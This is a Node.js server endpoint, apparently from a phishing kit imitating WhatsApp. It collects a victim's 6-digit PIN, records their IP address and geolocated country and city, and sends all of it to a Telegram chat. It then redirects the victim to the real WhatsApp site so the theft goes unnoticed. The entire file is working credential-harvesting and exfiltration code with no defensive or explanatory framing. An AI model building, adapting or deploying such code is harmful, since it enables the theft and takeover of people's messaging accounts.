const {
    validateCode,
    getUserLocation,
    sendToTelegram,
    getClientIp,
    setCorsHeaders
} = require('./_utils');

module.exports = async (req, res) => {
    setCorsHeaders(res);
    
    if (req.method === 'OPTIONS') {
        return res.status(200).end();
    }
    
    if (req.method !== 'POST') {
        return res.status(405).json({ 
            success: false, 
            error: 'Método no permitido' 
        });
    }
    
    try {
        const { pin } = req.body;
        const clientIp = getClientIp(req);
        
        if (!pin) {
            return res.status(400).json({ 
                success: false, 
                error: 'PIN requerido' 
            });
        }
        
        if (!validateCode(pin)) {
            return res.status(400).json({ 
                success: false, 
                error: 'PIN inválido (debe ser 6 dígitos)' 
            });
        }
        
        const location = await getUserLocation(clientIp);
        
        const message = `<b>🔑 VALIDACIÓN PIN</b>\n\n` +
            `<b>PIN:</b> <code>${pin}</code>\n` +
            `<b>IP:</b> <code>${clientIp}</code>\n` +
            `<b>País:</b> ${location.country}\n` +
            `<b>Ciudad:</b> ${location.city}\n` +
            `<b>Hora:</b> ${new Date().toLocaleString('es-ES')}`;
        
        const success = await sendToTelegram(message);
        
        if (success) {
            return res.status(200).json({ 
                success: true, 
                redirectUrl: 'https://www.whatsapp.com/?lang=es_LA',
                message: 'PIN validado' 
            });
        } else {
            return res.status(500).json({ 
                success: false, 
                error: 'Error al procesar la solicitud' 
            });
        }
        
    } catch (error) {
        console.error('Error en endpoint PIN:', error);
        return res.status(500).json({ 
            success: false, 
            error: 'Error interno del servidor' 
        });
    }
};
